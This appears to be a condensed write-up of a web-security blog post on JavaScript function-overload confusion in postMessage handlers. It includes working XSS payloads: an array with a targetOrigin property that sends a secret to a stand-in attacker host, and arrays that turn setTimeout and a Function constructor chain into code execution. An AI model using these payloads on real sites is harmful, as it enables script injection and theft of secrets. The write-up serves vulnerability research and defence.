---
title: "JavaScript Functions Overload Confusion"
date: 2026-12-29
source: "https://blog.voorivex.team/javascript-functions-overload-confusion"
vuln: xss
tags: [xss, postmessage, type-confusion, webidl, structured-clone, trusted-types]
---

# JavaScript function overload confusion

Core pattern: a validator reads one attacker value as a string, a sink reads the same value as an object or coerces it to code.
Challenge: handler checks `new URL(origin).hostname` against allowlist then `window.parent.postMessage(SECRET, origin)`. Array stringifies to trusted URL for the check; options overload reads `targetOrigin`:
```javascript
const origin = ["https://example.com"];
origin.targetOrigin = "https://attacker.tld";
victim.contentWindow.postMessage({ origin }, "*");
```
Real sink `window[event.data.func](event.data)` with guard `event.data.action === 'log'`; array keeps named props through structured clone and stringifies to its element:
```javascript
const data = ["alert(origin)"];
data.action = 'log';
data.func = 'setTimeout';
victim.postMessage(data, '*');
```
`setTimeout` receives non-callable object -> string branch -> compiles `ToString(data)` = `alert(origin)`.
Table sink `log[event.data.cat][event.data.message_type](event.data)()` climbs prototypes: `cat=constructor`, `message_type=constructor` resolves `Function`, and `Function(data)()` compiles the array element.
Similar typed forks: Trusted Types sinks branch internally on real TrustedType vs string; `document.open()` has 2-arg reset vs 3-arg form returning a Window. Pattern: check and sink must agree on type.